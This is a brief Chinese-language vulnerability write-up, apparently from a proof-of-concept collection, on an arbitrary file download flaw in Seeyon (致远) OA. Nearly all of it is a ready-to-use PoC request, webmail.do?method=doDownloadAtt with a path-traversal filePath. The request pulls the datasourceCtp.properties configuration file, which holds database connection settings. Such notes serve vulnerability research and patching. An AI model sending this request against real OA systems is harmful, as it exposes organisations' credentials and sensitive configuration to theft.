
## 漏洞描述

致远OA存在任意文件下载漏洞，攻击者可利用该漏洞下载任意文件，获取敏感信息

## 漏洞复现

验证POC

```php
/seeyon/webmail.do?method=doDownloadAtt&filename=test.txt&filePath=../conf/datasourceCtp.properties
```

在漏洞的OA 系统将会下载 datasourceCtp.properties 配置文件

